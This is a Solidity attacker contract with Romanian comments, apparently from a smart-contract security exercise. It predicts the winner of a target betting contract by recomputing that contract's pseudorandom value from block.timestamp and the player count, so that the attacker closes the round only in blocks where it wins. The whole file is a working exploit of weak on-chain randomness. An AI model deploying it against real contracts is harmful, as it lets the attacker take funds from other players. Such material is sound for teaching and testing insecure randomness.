// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {TimestampBetting} from "./TimestampBetting.sol";
import {ConditionalBettingAttacker} from "./ConditionalBettingAttacker.sol";

/// @notice Cumpara un bilet si incheie runda doar intr-un bloc in care castiga
contract TimestampAttacker is ConditionalBettingAttacker {
    constructor(TimestampBetting _target) ConditionalBettingAttacker(_target) {}

    /// @notice Recalculeaza numarul pseudoaleator folosit de contractul tinta
    function predictedWinner() public view override returns (address) {
        address[] memory players = target.getPlayers();
        uint256 randomness = uint256(keccak256(abi.encodePacked(block.timestamp, players.length)));
        return players[randomness % players.length];
    }
}
